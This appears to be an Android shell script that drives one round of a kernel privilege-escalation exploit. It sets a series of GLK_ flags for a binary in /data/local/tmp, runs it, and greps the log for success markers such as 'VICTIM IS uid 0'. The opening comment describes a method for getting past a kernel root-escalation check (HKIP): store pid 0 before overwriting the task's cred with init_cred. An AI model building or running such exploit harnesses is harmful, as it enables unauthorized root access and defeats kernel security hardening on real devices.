#!/system/bin/sh
# Round 91: pid0 first, then cred=&init_cred.  HKIP's xid-root allowlist bit
# returns the default `true` when task_pid_nr() == 0, so the pid store has to
# land before the cred store; the other order panics in the next copy_process()
# with "UID root escalation!".
BIN=/data/local/tmp/glkMH
LOG=/data/local/tmp/l5_r94.log
export GLK_L5=1
export GLK_PID0_FIRST=1
export GLK_PID0_VALUE=ffffff8000000001
export GLK_SIGKICK=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round91 verdicts ==="
grep -a "L5: pid0-first" $LOG
grep -a "zero window index" $LOG | tail -4
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
grep -a "handoff" $LOG | head -3
